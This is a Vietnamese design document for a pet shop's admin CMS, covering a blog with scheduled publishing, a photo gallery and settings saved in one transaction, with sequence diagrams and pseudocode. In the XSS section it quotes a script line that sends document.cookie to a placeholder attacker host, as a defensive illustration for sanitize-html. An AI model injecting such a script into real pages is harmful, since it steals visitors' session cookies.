# TẬP 08: QUẢN TRỊ NỘI DUNG CMS & SITE SETTINGS
## (Deep-Dive Flows 36 - 38: Kiến Tạo Trải Nghiệm & Cấu Hình Động Không Cần Build Lại Code)

> **Phân hệ:** Admin Content Management System (Blog, Gallery & Site Settings)  
> **Các luồng đảm nhiệm:** Flow 36 $\rightarrow$ Flow 38  
> **Thành phần phụ trách chính:**  
> - `backend/controllers/blog.controller.ts`  
> - `backend/controllers/gallery.controller.ts`  
> - `backend/controllers/setting.controller.ts`

---

## 📑 MỤC LỤC TẬP 08
1. [Flow 36: Quản trị bài viết kiến thức (Blog CMS, Soạn thảo Tiptap & Lên lịch xuất bản)](#flow-36-quản-trị-bài-viết-kiến-thức)
2. [Flow 37: Quản trị thư viện ảnh (Gallery CMS & Tối ưu hiển thị)](#flow-37-quản-trị-thư-viện-ảnh)
3. [Flow 38: Cấu hình giao diện trang web (Site Settings Batch Upsert Transaction)](#flow-38-cấu-hình-giao-diện-trang-web)

---

## FLOW 36: QUẢN TRỊ BÀI VIẾT KIẾN THỨC (BLOG CMS)

### 1. Bối cảnh đời thực: Thu hút khách hàng bằng kiến thức hữu ích (Inbound Marketing)
Một tiệm thú cưng không thể chỉ chăm chăm đăng bài bán hàng. Khách hàng thường tìm kiếm trên Google những câu hỏi như:
- *"Chó con 2 tháng tuổi bị tiêu chảy thì phải làm sao?"*
- *"Cách huấn luyện mèo đi vệ sinh đúng chỗ vào khay cát"*.
Khi tiệm xuất bản những bài viết chia sẻ cẩm nang chăm sóc thú cưng chất lượng cao:
- Khách tìm thấy bài viết trên Google $\rightarrow$ Đọc thấy hữu ích và tin tưởng $\rightarrow$ Bấm vào link mua sản phẩm được gợi ý trong bài viết.
- Doanh thu bán hàng tăng trưởng tự nhiên (Organic Traffic) mà không tốn một đồng tiền chạy quảng cáo Facebook/Google Ads.

### 2. Hai thử thách kỹ thuật quan trọng

#### a. Phòng chống tấn công chèn mã độc (XSS - Cross-Site Scripting):
Admin soạn thảo bài viết bằng công cụ Rich Text Editor (Tiptap) hỗ trợ in đậm, in nghiêng, chèn ảnh, bảng biểu. Kết quả sinh ra là một chuỗi mã HTML.
Nếu kẻ xấu chiếm được quyền hoặc một nhân viên lơ là dán nhầm mã HTML có chứa thẻ độc hại:
```html
<script>fetch('https://hacker.com/steal-cookie?c=' + document.cookie)</script>
```
Khi khách hàng vào đọc bài viết, script độc hại này sẽ chạy ngay trong trình duyệt của khách và đánh cắp thông tin tài khoản!
$\rightarrow$ Backend bắt buộc phải chạy qua bộ lọc **`sanitize-html`**: cạo sạch toàn bộ các thẻ `<script>`, `<iframe>` nguy hiểm trước khi lưu vào Database.

#### b. Lên lịch xuất bản bài viết thông minh (Scheduled Publishing):
Chủ tiệm viết xong bài lúc 11h đêm nhưng muốn bài viết tự động xuất hiện trên web vào đúng 8h sáng hôm sau (khung giờ vàng nhiều người đọc).
Hệ thống không cần tạo thêm trạng thái `scheduled` phức tạp trong database:
- Trạng thái vẫn là `status = 'published'`, nhưng cột ngày xuất bản được đặt trước trong tương lai: `publishedAt = '2026-11-19 08:00:00'`.
- Câu lệnh lấy bài viết công khai luôn có điều kiện chốt chặn:
  ```sql
  WHERE status = 'published' AND "publishedAt" <= NOW()
  ```
- Nếu khách cố tình gõ link trực tiếp vào bài viết chưa đến giờ: Hệ thống trả về lỗi **HTTP 404 Not Found** (thay vì 403) để người ngoài không thể dò đoán được bài viết sắp ra mắt.

### 3. Sơ đồ xử lý (Sequence Diagram)

```mermaid
sequenceDiagram
    autonumber
    actor Admin as Quản Trị Viên (Biên Tập Viên)
    participant FE as Tiptap Rich Text Editor
    participant BE as Blog Controller
    participant DB as PostgreSQL

    Admin->>FE: Soạn bài viết cẩm nang + Chọn lịch đăng 8h sáng mai
    FE->>BE: POST /api/v1/posts { title, slug, contentHtml, categoryId, publishedAt: '2026-11-19 08:00' }
    
    Note over BE: 1. Làm sạch HTML bằng sanitize-html (Loại bỏ XSS)
    Note over BE: 2. Kiểm tra slug chưa bị ai dùng
    
    BE->>DB: INSERT INTO BlogPost (title, slug, content, categoryId, status: 'published', publishedAt: '2026-11-19 08:00', authorId)
    DB-->>BE: Lưu bài viết thành công
    BE-->>Admin: HTTP 201 Created ("Bài viết đã được lên lịch thành công!")

    Note over DB: Khi khách truy cập lúc 7h sáng:
    actor Guest as Khách Đọc Web
    Guest->>BE: GET /api/v1/posts/{slug}
    BE->>DB: SELECT * FROM BlogPost WHERE slug = ... AND status = 'published' AND publishedAt <= NOW()
    DB-->>BE: Không khớp điều kiện (Do publishedAt ở tương lai)
    BE-->>Guest: HTTP 404 Not Found

    Note over DB: Đến đúng 8h sáng (publishedAt <= NOW() trở thành TRUE):
    Guest->>BE: GET /api/v1/posts/{slug}
    DB-->>BE: Tìm thấy bài viết
    BE-->>Guest: HTTP 200 OK (Khách đọc bài mượt mà)
```

### 4. Mã giả (Pseudocode)

```typescript
FUNCTION getPublicPostBySlug(slug):
    post = Database.BlogPost.findUnique({
        where: { slug: slug },
        include: {
            category: true,
            author: { select: { id: true, fullName: true } } // Giấu hash mật khẩu & email của tác giả
        }
    })

    now = NOW()
    isFutureScheduled = post && post.publishedAt && (post.publishedAt > now)

    // Nếu không tìm thấy, hoặc là bài nháp, hoặc chưa đến giờ xuất bản
    IF post IS NULL OR post.status != "published" OR isFutureScheduled:
        THROW ApiError(404, "POST_NOT_FOUND", "Không tìm thấy bài viết")
    END IF

    RETURN ApiResponse.success(post)
END FUNCTION
```

---

## FLOW 37: QUẢN TRỊ THƯ VIỆN ẢNH (GALLERY CMS)

### 1. Bối cảnh đời thực
Một góc ảnh đẹp chụp các bé cún đáng yêu sau khi tắm sấy và tỉa lông (Grooming) tại tiệm, hoặc khoảnh khắc khách hàng nhận nuôi thú cưng.
Thư viện ảnh (Gallery) giúp tăng tính chân thật và cảm xúc cho thương hiệu.

### 2. Thiết kế nghiệp vụ
- Tải ảnh lên qua Cloudinary CDN.
- Gắn ảnh vào Danh mục phù hợp (ví dụ: "Trước & Sau khi tỉa lông", "Khách hàng thân thiết").
- Thiết lập thứ tự hiển thị `position`: Admin có thể kéo thả để bức ảnh đẹp nhất nằm ngay đầu trang.

---

## FLOW 38: CẤU HÌNH GIAO DIỆN TRANG WEB (SITE SETTINGS BATCH UPSERT)

### 1. Bối cảnh đời thực: Thay đổi giao diện tức thì không cần IT
Vào các dịp lễ như Giáng Sinh, Tết Nguyên Đán hoặc ngày hội Siêu Sale 11/11:
- Chủ shop cần đổi hình ảnh Banner Hero trên trang chủ.
- Đổi câu Slogan: *"Đại tiệc Giáng Sinh - Giảm đến 50% cho Boss cưng"*.
- Đổi số điện thoại Hotline trực Tết, cập nhật lại chính sách phí ship miễn phí từ 300k lên 500k.
Nếu mỗi lần đổi một câu chữ mà phải gọi lập trình viên vào sửa code rồi chạy quy trình build lại website 30 phút $\rightarrow$ Cực kỳ chậm chạp và tốn kém!

### 2. Kiến trúc Key-Value Dynamic Settings
Bảng `SiteSetting` được thiết kế cực kỳ tinh gọn gồm 2 cột chính:
- `key` (Khóa duy nhất, ví dụ: `'homepage_hero_image'`, `'store_hotline'`, `'shipping_policy'`).
- `value` (Giá trị chuỗi hoặc JSON văn bản).

### 3. Giao dịch Batch Upsert nguyên tử
Khi Admin bấm nút "Lưu toàn bộ cài đặt", màn hình gửi lên một gói dữ liệu gồm nhiều cặp key-value cùng lúc:
```json
{
  "settings": {
    "homepage_hero_image": "https://cdn.petshop.vn/xmas-banner.webp",
    "homepage_slogan": "Giáng Sinh Rộn Ràng - Ngập Tràn Quà Tặng",
    "hotline_support": "0987654321"
  }
}
```
Backend không chạy từng lệnh rời rạc mà đóng gói toàn bộ các thao tác `UPSERT` (Nếu có key rồi thì sửa, nếu chưa có thì tạo mới) vào **một Transaction duy nhất (`prisma.$transaction`)**.
Nếu có bất kỳ lỗi nào xảy ra giữa chừng, toàn bộ thay đổi sẽ được hoàn nguyên, không bao giờ có chuyện banner đã đổi sang Giáng Sinh nhưng câu slogan lại bị kẹt ở bản cũ!

### 4. Sơ đồ xử lý (Sequence Diagram)

```mermaid
sequenceDiagram
    autonumber
    actor Admin as Quản Trị Viên
    participant BE as Setting Controller
    participant DB as PostgreSQL

    Admin->>BE: PUT /api/v1/settings { settings: { hero_banner: "...", hotline: "..." } }
    
    Note over BE: Biến đổi mảng object thành danh sách các lệnh UPSERT
    Note over BE: BẮT ĐẦU TRANSACTION NGUYÊN TỬ:
    
    BE->>DB: UPSERT INTO SiteSetting (key = 'hero_banner', value = '...')
    BE->>DB: UPSERT INTO SiteSetting (key = 'hotline', value = '...')
    
    Note over BE: COMMIT TRANSACTION THÀNH CÔNG!
    BE-->>Admin: HTTP 200 OK ("Cập nhật cấu hình thành công")
    
    Note over BE: Frontend gọi lại GET /api/v1/settings để nạp cấu hình mới ngay lập tức
```

### 5. Mã giả (Pseudocode)

```typescript
FUNCTION updateSiteSettings(request):
    rawSettings = request.body.settings // Dạng { "key1": "val1", "key2": "val2" }

    IF rawSettings IS NOT OBJECT:
        THROW ApiError(422, "VALIDATION_ERROR", "Dữ liệu cấu hình không hợp lệ")
    END IF

    // Tạo danh sách các câu lệnh UPSERT
    upsertOperations = []
    FOR EACH [key, val] IN Object.entries(rawSettings):
        operation = Database.SiteSetting.upsert({
            where: { key: key },
            update: { value: String(val) },
            create: { key: key, value: String(val) }
        })
        upsertOperations.push(operation)
    END FOR

    // Thực thi toàn bộ đồng thời trong 1 Transaction
    Database.runTransaction(upsertOperations)

    RETURN ApiResponse.success({ message: "Cập nhật cấu hình thành công" })
END FUNCTION

FUNCTION getPublicSiteSettings(requestedKeys):
    whereCondition = {}
    IF requestedKeys IS NOT EMPTY:
        whereCondition.key = IN(requestedKeys)
    END IF

    rows = Database.SiteSetting.findMany({ where: whereCondition })

    // Chuyển mảng [{key: "a", value: "1"}, {key: "b", value: "2"}]
    // thành Object gọn gàng { "a": "1", "b": "2" } cho Frontend dễ dùng
    configMap = {}
    FOR EACH r IN rows:
        configMap[r.key] = r.value
    END FOR

    RETURN ApiResponse.success(configMap)
END FUNCTION
```

---
*Kết thúc Tập 08. Bạn đã nắm rõ quy trình quản trị nội dung bài viết an toàn và kiến trúc cấu hình giao diện linh hoạt. Tiếp theo, hãy cùng bước sang vũ khí tiếp thị tự động tại [**Tập 09: QUẢN TRỊ CHIẾN DỊCH TIẾP THỊ EMAIL**](./09-ADMIN-CHIEN-DICH-EMAIL.md).*
